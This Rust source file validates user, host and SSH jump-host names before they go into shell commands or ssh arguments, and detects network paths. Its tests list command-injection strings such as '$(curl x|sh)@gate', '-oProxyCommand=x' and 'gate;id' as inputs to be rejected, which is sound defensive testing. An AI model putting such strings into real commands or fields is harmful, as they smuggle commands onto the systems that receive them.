//! Which user and host names are safe to hand on as they are.
//!
//! A name given by a file, a form or an SSH config ends up in a command a
//! shell runs (a `ProxyCommand`, a copied `ssh` line) or among the arguments of
//! `ssh`. Real names are made of letters, digits and a few marks, so anything
//! else is refused rather than quoted: no quoting is right for every shell.

/// Whether `name` is a user or host name that can be put in a command line, or
/// given to a program as a word, without being taken for anything else.
///
/// A name may hold letters, digits, spaces (Windows user names have them) and
/// `_ - . : @ + \`, and does not start with a dash, which a program would read
/// as an option.
pub(crate) fn is_plain(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('-')
        && name.chars().all(|c| {
            c.is_alphanumeric() || matches!(c, ' ' | '_' | '-' | '.' | ':' | '@' | '+' | '\\')
        })
}

/// Whether the jump host `hop`, written as `ssh -J` does (`user@host:port`, or the
/// name of a host in the SSH config), is made of plain names.
pub(crate) fn hop_is_plain(hop: &str) -> bool {
    let (user, address) = hop
        .rsplit_once('@')
        .map_or((None, hop), |(user, rest)| (Some(user), rest));
    let address = address.trim_start_matches('[').replace(']', "");
    user.is_none_or(is_plain) && is_plain(&address)
}

/// Whether `path` names a file on another machine (`\\server\share`, `//server/share` or
/// a Windows device path), which opening would make this one sign in to.
pub(crate) fn is_network_path(path: &str) -> bool {
    let path = path.trim_start();
    path.starts_with("\\\\") || path.starts_with("//")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn real_names_are_plain() {
        for name in [
            "ana",
            "build.example.com",
            "ana-lopez_2",
            "2001:db8::1",
            "me@corp.example",
            "Ana Lopez",
            "CORP\\ana",
            "bücher.example",
        ] {
            assert!(is_plain(name), "{name}");
        }
    }

    #[test]
    fn what_a_shell_or_ssh_would_act_on_is_not() {
        for name in [
            "",
            "-oProxyCommand=x",
            "a;b",
            "a|b",
            "a&b",
            "$(id)",
            "`id`",
            "a\"b",
            "a'b",
            "a b>c",
            "a%h",
            "a\nb",
            "a*",
            "a(b)",
        ] {
            assert!(!is_plain(name), "{name:?}");
        }
    }

    #[test]
    fn a_hop_is_plain_when_its_user_and_address_are() {
        for hop in [
            "gate",
            "me@gate:2222",
            "Ana Lopez@gate",
            "[::1]:22",
            "a@b@c",
        ] {
            assert!(hop_is_plain(hop), "{hop}");
        }
        for hop in [
            "$(curl x|sh)@gate",
            "a&calc&@gate",
            "gate;id",
            "-oX=y@gate",
            "me@-gate",
        ] {
            assert!(!hop_is_plain(hop), "{hop}");
        }
    }

    #[test]
    fn a_path_to_another_machine_is_found_by_its_start() {
        for path in [
            "\\\\server\\share\\id",
            "//server/share/id",
            "\\\\?\\UNC\\s\\x",
        ] {
            assert!(is_network_path(path), "{path}");
        }
        for path in ["C:\\keys\\id", "/home/ana/.ssh/id", "~/.ssh/id", "keys/id"] {
            assert!(!is_network_path(path), "{path}");
        }
    }
}
